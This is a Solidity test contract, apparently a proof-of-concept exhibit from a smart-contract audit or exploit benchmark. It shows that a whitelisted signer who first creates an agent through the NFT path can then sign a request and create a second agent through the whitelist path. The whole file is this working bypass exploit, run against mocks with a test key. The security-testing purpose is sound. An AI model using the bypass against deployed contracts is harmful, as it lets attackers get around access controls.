// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L06_r1 is ExhibitHarness {
    MockERC721 internal nft;
    address internal signer;
    uint256 internal constant PK = 0xA11CE;
    string internal constant PROPOSAL = "proposal";
    string internal constant SERVER = "server";

    function _setup() private {
        signer = vm.addr(PK);
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(signer);
        nft.mint(signer, 1);
        nft.mint(signer, 2);
    }

    function _createViaNFT() private returns (bytes32) {
        vm.prank(signer);
        return blueprint.createAgentWithNFT(bytes32(uint256(1)), PROPOSAL, address(0), SERVER, 1);
    }

    function _sign(bytes32 projectId) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setup();

        bytes32 req1 = _createViaNFT();
        assertTrue(req1 != bytes32(0), "first agent not created");
        assertEq(uint256(blueprint.whitelistUsers(signer)), 1, "whitelist status should remain Issued");

        bytes32 projectId2 = bytes32(uint256(2));
        bytes memory sig = _sign(projectId2);
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithWhitelistUsersWithSig(bytes32,string,address,string,uint256,bytes)",
            projectId2,
            PROPOSAL,
            address(0),
            SERVER,
            2,
            sig
        );

        bool ok = _bypass("whitelistSecondAgentAfterNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed: second agent creation reverted");
        assertEq(uint256(blueprint.whitelistUsers(signer)), 2, "whitelist status not Pickup after second agent");
    }
}
